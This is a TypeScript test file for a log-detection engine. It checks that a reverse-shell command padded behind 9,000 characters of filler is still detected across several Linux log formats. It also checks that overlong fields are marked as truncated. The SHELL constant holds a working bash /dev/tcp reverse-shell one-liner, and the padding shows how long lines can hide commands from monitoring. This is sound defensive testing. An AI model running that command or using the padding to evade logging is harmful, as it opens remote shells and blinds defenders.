/**
 * What a program wrote is looked at as far as any field is (S77). `message` keeps the first 8,192
 * characters of a line, and what came after them in a line of text was in nothing that a rule looks
 * at: a command behind 8,300 spaces passed, and nothing said that there was more.
 */
import { join } from 'node:path';
import type { SourceType } from '@centinela/shared';
import { describe, expect, it } from 'vitest';
import { createEngine } from '../../src/detection/engine.js';
import { loadRuleSet } from '../../src/detection/index.js';
import { MAX_FIELD_LENGTH, WHOLE_LINE_FIELD } from '../../src/parsers/common.js';
import { createParserRegistry } from '../../src/parsers/index.js';
import { repoRoot } from '../../src/paths.js';
import { testId } from '../detection/helpers.js';
import {
  journalEntry,
  processCreate,
  sysmonJournalEntry,
  sysmonXml,
} from './sysmon-linux-samples.js';

const parsers = createParserRegistry();
const rules = loadRuleSet(join(repoRoot, 'rules'));
const receivedAt = new Date('2026-12-28T19:05:00Z');
function eventOf(source: SourceType, line: string) {
  const parsed = parsers.get(source)?.parse(line, {
    ...{ source, host: 'app-01', receivedAt, timezone: 'UTC' },
  });
  if (!parsed?.ok) throw new Error(parsed?.reason ?? 'no parser');
  return parsed.event;
}
type Event = ReturnType<typeof eventOf>;
const alertsOf = (event: Event): string[] =>
  createEngine(rules)
    .process({ ...event, id: testId(), ingestedAt: receivedAt.toISOString() })
    .map(({ rule }) => rule.title);

const SHELL = 'bash -i >& /dev/tcp/203.0.113.45/4444 0>&1';
/** The same text of a program, by how it comes. */
const LOGS: ReadonlyArray<readonly [SourceType, (text: string) => string]> = [
  ['linux_auth', (text) => `Dec 28 14:03:12 app-01 bash[811]: ${text}`],
  ['journald', (text) => journalEntry({ SYSLOG_IDENTIFIER: 'bash', _COMM: 'bash', MESSAGE: text })],
  [
    'syslog',
    (text) =>
      JSON.stringify({
        message: `<30>1 2026-12-28T14:03:12-05:00 app-01 bash 811 - - ${text}`,
        ...{ product: 'linux', transport: 'tcp', peer: '10.0.4.7' },
      }),
  ],
];

describe.each(LOGS)('a long line of %s', (source, write) => {
  it('is looked at after what is kept of it as a message', () => {
    expect(alertsOf(eventOf(source, write(SHELL)))).toContain(
      'Suspicious Reverse Shell Command Line',
    );
    for (const filler of [' ', 'x', 'ñ']) {
      const event = eventOf(source, write(`${filler.repeat(9_000)} ${SHELL}`));
      expect(event.message).toHaveLength(8_192);
      expect(event.fields[WHOLE_LINE_FIELD]).toContain(SHELL);
      expect(event.fields).not.toHaveProperty('log.flags');
      expect(alertsOf(event)).toContain('Suspicious Reverse Shell Command Line');
    }
  });

  it('is marked when a field does not hold it either', () => {
    const { fields } = eventOf(source, write(`${'x'.repeat(MAX_FIELD_LENGTH)} ${SHELL}`));
    expect(fields[WHOLE_LINE_FIELD]).toHaveLength(MAX_FIELD_LENGTH);
    expect(fields['log.flags']).toBe('truncated');
  });

  it('has no field more when the message has all of it', () => {
    expect(eventOf(source, write(SHELL)).fields).not.toHaveProperty(WHOLE_LINE_FIELD);
  });
});

describe('a long event of Sysmon for Linux', () => {
  it('has in its fields all that its line says', () => {
    const CommandLine = `${'x'.repeat(9_000)} ${SHELL}`;
    const xml = sysmonXml(1, processCreate({ CommandLine }));
    const event = eventOf('journald', sysmonJournalEntry(xml));
    expect(event.fields['CommandLine']).toContain(SHELL);
    expect(event.fields).not.toHaveProperty(WHOLE_LINE_FIELD);
  });
});
